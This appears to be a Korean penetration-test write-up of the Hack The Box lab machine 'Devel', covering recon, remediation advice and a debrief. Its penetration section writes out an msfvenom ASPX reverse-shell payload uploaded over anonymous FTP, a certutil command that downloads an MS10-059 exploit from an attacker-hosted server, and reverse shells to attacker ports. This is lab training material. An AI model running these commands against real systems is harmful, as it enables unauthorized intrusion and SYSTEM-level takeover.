---
title: HTB_DEVEL_windows
date: 2026-12-08 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - windows
  - iis
  - ftp
  - aspx-webshell
  - ms10-059
  - privilege-escalation
toc: true
---


대상 IP: 10.129.150.61
날짜: 2026.12.15

---

## 1.0 Report – High-Level Summary

HTB_Devel(10.129.150.61)을 대상으로 모의해킹을 수행하였다. 대상 Windows 서버는 IIS 7.5 웹 서버(ASP.NET)와 FTP 서비스를 함께 운영하고 있었으며, **FTP 익명 로그인이 허용되고 그 디렉터리가 IIS 웹 루트와 동일**하여 인증 없이 웹에서 실행 가능한 파일을 업로드할 수 있는 상태였다. 이 구조를 이용해 ASPX 리버스 셸을 FTP로 업로드한 뒤 웹으로 실행하여 저권한 셸(`iis apppool\web`)을 획득하였다. 이후 `systeminfo` 출력을 WESNG로 분석하여 미패치 커널 취약점을 식별하였고, **MS10-059(Chimichurri, CVE-2010-2554) 로컬 권한 상승** 익스플로잇으로 `NT AUTHORITY\SYSTEM` 권한을 확보하여 user/root 플래그를 모두 획득하였다.

### 1.1 Report – Recommendations

| 취약점                                        | 조치 방안                                                   |
| ------------------------------------------ | ------------------------------------------------------- |
| FTP 익명 로그인 + 쓰기 허용                         | 익명 로그인을 비활성화하고, 업로드 권한을 인증된 계정으로 제한                     |
| FTP 디렉터리와 IIS 웹 루트 공유                      | 업로드 경로와 웹 실행 경로를 분리하고, 업로드 디렉터리에 스크립트 실행(Execute) 권한 제거 |
| 실행 가능한 확장자(.aspx) 업로드 허용                   | 업로드 가능한 확장자를 화이트리스트로 제한하고, 웹 핸들러의 스크립트 실행 차단            |
| 미패치 OS (Windows 7 / Server 2008, MS10-059) | 최신 보안 패치 적용 및 지원 종료 OS 교체                               |
| 과도한 서비스 권한                                 | 애플리케이션 풀·서비스 계정을 최소 권한으로 구성하여 로컬 권한 상승의 영향 범위 축소        |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

```
#nmap 빠른 탐지
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.150.61 

#nmap 정밀 탐지
nmap -sC -sV -p 21,80 -oN nmap/scan02.txt 10.129.150.61
```

#### Result

nmap 스캔
![](/assets/img/devel/01_nmap_scan_result.png)

#### Analysis

| PORT | STATE | SERVICE | VERSION |
|---|---|---|---|
| 21 | open | ftp | Microsoft ftpd (익명 로그인 허용) |
| 80 | open | http | Microsoft IIS httpd 7.5 (ASP.NET) |
> 분석: 21번 FTP와 80번 HTTP(IIS 7.5)만 개방되어 있다. FTP는 익명 로그인 가능 여부를, HTTP는 IIS 기본 페이지와 업로드 가능 여부를 확인했다. 특히 FTP로 업로드한 파일이 IIS 웹 루트에서 접근, 실행된다면, 웹에서 실행 가능한 확장자(.aspx)를 올려 코드 실행으로 연결할 수 있다.

### 2.2 Report – Service Enumeration

#### Execution

```
#html 가져오기 
curl -i http://10.129.150.61

#ftp 익명 로그인
ftp 10.129.150.61

#파일 업로드 확인
put ftp_test.txt
```

#### Result

html 추출
```
HTTP/1.1 200 OK
Content-Type: text/html
Last-Modified: Fri, 17 Mar 2017 14:37:30 GMT
Accept-Ranges: bytes
ETag: "37b5ed12c9fd21:0"
Server: Microsoft-IIS/7.5    <--[IIS 7.5]
X-Powered-By: ASP.NET  <--[ASP.NET → .aspx 실행 가능]
Date: Tue, 15 Dec 2026 10:37:15 GMT
Content-Length: 689

<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<meta http-equiv="Content-Type" content="text/html; charset=iso-8859-1" />
<title>IIS7</title>
<style type="text/css">
<!--
body {
	color:#000000;
	background-color:#B3B3B3;
	margin:0;
}

#container {
	margin-left:auto;
	margin-right:auto;
	text-align:center;
	}

a img {
	border:none;
}

-->
</style>
</head>
<body>
<div id="container">
<a href="http://go.microsoft.com/fwlink/?linkid=66138&amp;clcid=0x409"><img src="welcome.png" alt="IIS7" width="571" height="411" /></a>
</div>
</body>
</html>
```

ftp 익명 로그인 및 파일 삽입 확인
![](/assets/img/devel/03_ftp_login_put_success.png)

#### Analysis

| VERSION           | EXPLOIT NAME                                                         | CVE           | EDB-ID |
| ----------------- | -------------------------------------------------------------------- | ------------- | ------ |
| Windows (IIS 7.5) | Windows Kernel – 'Chimichurri' Local Privilege Escalation (MS10-059) | CVE-2010-2554 | 14610  |
>분석: 웹 서버는 IIS 7.5 기본 페이지(`IIS7`)를 서빙 중이었고, 응답 헤더의 `X-Powered-By: ASP.NET`으로 ASP.NET 핸들러가 활성화되어 있어 **.aspx 파일이 서버에서 실행**가능하다는 것을 확인했다. FTP는 익명 로그인이 허용되었고, `put`으로 테스트 파일 업로드에 성공하여 **쓰기 권한**이 있음을 확인하였다. 업로드된 파일이 `http://10.129.150.61/`에서 그대로 접근되는 것으로 보아 **FTP 디렉터리와 IIS 웹 루트가 동일**함을 알 수 있었다. 즉 "익명 FTP 쓰기 + IIS의 .aspx 실행"이 결합되어, 인증 없이 웹 셸 업로드를 통한 원격 코드 실행이 가능한 구조다.

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
- 익명 FTP 쓰기 + IIS .aspx 실행 → ASPX 리버스 셸 업로드를 통한 원격 코드 실행

**System Vulnerable:** 
10.129.150.61 (Devel, Microsoft IIS 7.5 / ASP.NET, Windows)

**Vulnerability Explanation:** 
- FTP 익명 로그인이 허용되고 그 디렉터리가 IIS 웹 루트와 동일하여, 인증 없이 `.aspx` 파일을 업로드한 뒤 웹으로 요청하면 IIS가 이를 실행한다. 이를 이용해 리버스 셸이 포함된 ASPX 페이지를 올려 저권한 셸을 획득하였다.

**Privilege Escalation Vulnerability:** 
- MS10-059(Chimichurri, CVE-2010-2554) — Windows 커널의 로컬 권한 상승 취약점. 미패치 OS에서 저권한 셸로 실행하면 `NT AUTHORITY\SYSTEM` 권한을 획득할 수 있다.

**Vulnerability Fix:** 
- FTP 익명 쓰기 차단, 업로드 경로와 웹 실행 경로 분리, 업로드 확장자 화이트리스트, 최신 보안 패치 적용(MS10-059).

**Severity:** 
- Critical — 인증 없는 웹 셸 업로드(RCE)에서 로컬 커널 취약점을 통한 SYSTEM 권한 상승까지 체인으로 연결됨.

#### 초기 침투 (Initial Access)

[실패 및 오류]
별도의 실패 및 오류는 없었다.

[성공]
```
#payload 생성
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.109 LPORT=4000 -f aspx > payload.aspx

#payload 삽입
put payload.aspx

#4000번 포트 수신
nc -lvnp 4000
```

payload 생성
![](/assets/img/devel/04_payload_create.png)
payload 삽입
![](/assets/img/devel/05_put_payload.png)
4000 리스닝 포트
![](/assets/img/devel/06_login_in_window.png)

> 설명: FTP로 업로드한 `payload.aspx`를 `http://10.129.150.61/payload.aspx`로 요청하자 IIS가 이를 실행하여 4000번 리스너로 리버스 셸이 연결되었다. 이 시점의 권한은 IIS 애플리케이션 풀 계정(`iis apppool\web`)으로, 저권한 상태다.

#### 권한 상승 (Privilege Escalation)

`systeminfo` 출력을 WESNG로 분석해 미패치 커널 취약점(MS10-059)을 식별하고, 해당 익스플로잇을 업로드·실행하여 SYSTEM 셸을 획득한다.

```
#시스템 정보 확인
c:\Windows>systeminfo
systeminfo
```

시스템 정보
![](/assets/img/devel/07_sysinfo.png)

```
#wesng 취약점 탐지
python3 wes.py ~/Documents/htb/devel/sysinfo.txt --impact "Elevation of Privilege"

#참고 사이트
https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS10-059

#파이썬 포트 열기 (공격자 호스팅)
python3 -m http.server 5000

#윈도우에서 공격자 로컬 파일 다운로드
c:\Windows\Temp>certutil -urlcache -split -f http://10.10.14.109:5000/MS10-059.exe

#다운받은 파일 실행 (4001 포트로 리버스 셸)
c:\Windows\Temp>MS10-059.exe 10.10.14.109 4001

#리스닝 포트 
nc -lvnp 4001
```

wesng 취약점 탐지 및 확인
![](/assets/img/devel/08_wesng_search_exploit.png)

취약점 확인
![](/assets/img/devel/09_find_exploit.png)

취약점 실행
![](/assets/img/devel/10_execute_exploit.png)
![](/assets/img/devel/11_execute_success.png)

설치 성공
![](/assets/img/devel/12_execute_success2.png)

파일 업로드 및 리스닝 포트 4001로 리버스 셸 받기
![](/assets/img/devel/13_upload.png)
![](/assets/img/devel/14_listening_port_4001.png)

> 설명: `systeminfo` 결과를 WESNG로 분석하여 미패치 로컬 권한 상승 취약점 MS10-059(Chimichurri)를 식별하였다. 공격자 측에서 `python3 -m http.server`로 익스플로잇 바이너리를 호스팅하고, 저권한 셸에서 `certutil`로 이를 `C:\Windows\Temp`에 다운로드한 뒤 실행하였다. 익스플로잇이 공격자 IP/포트(4001)로 상승된 셸을 연결해 주며, 리스너에서 SYSTEM 권한 셸을 수신하였다.

**Proof:**
```
#whoami로 자격확인
c:\Windows\Temp>whoami
whoami
nt authority\system  <--[SYSTEM 권한]
```

user flag
![](/assets/img/devel/15_user_flag.png)
![](/assets/img/devel/16_user_flag2.png)

root flag
![](/assets/img/devel/17_root_flag.png)

```
c:\Users\babis\Desktop>type user.txt
<user flag 값>

c:\Users\Administrator\Desktop>type root.txt
<root flag 값>
```

### 2.4 Report – House Cleaning

본 침투테스트는 User/Root 플래그 확보를 목표로 하였으며, 지속성(persistence) 확보나 횡적 이동(lateral movement), 신규 계정 생성은 수행하지 않았다. 

---

## Debrief (참고용)

- **익명 FTP 쓰기 + 웹 실행 경로 공유**: FTP 업로드 디렉터리가 IIS 웹 루트와 동일하고 .aspx 실행이 가능하면, 인증 없이 웹 셸을 올려 즉시 RCE로 이어진다. 업로드 경로와 실행 경로는 반드시 분리해야 한다.
- **systeminfo → WESNG 워크플로우**: 저권한 셸 확보 후 `systeminfo` 출력을 WESNG로 분석하면 미패치 커널 취약점을 체계적으로 식별할 수 있다. 미패치 OS에서는 커널 로컬 권한 상승(MS10-059 등)이 유력한 경로다.
- **certutil을 이용한 파일 전송**: 윈도우 환경에서 `certutil -urlcache -split -f`는 추가 도구 없이 공격자 서버의 파일을 내려받는 LOLBin 기법으로 자주 쓰인다는 검색 결과가 있었다.
- **패치 관리의 중요성**: 2010년 취약점(MS10-059)이 미패치로 남아 있어 저권한에서 SYSTEM으로의 상승이 가능했다. 지원 종료 OS와 미적용 패치는 그 자체로 치명적 권한 상승 벡터가 된다.
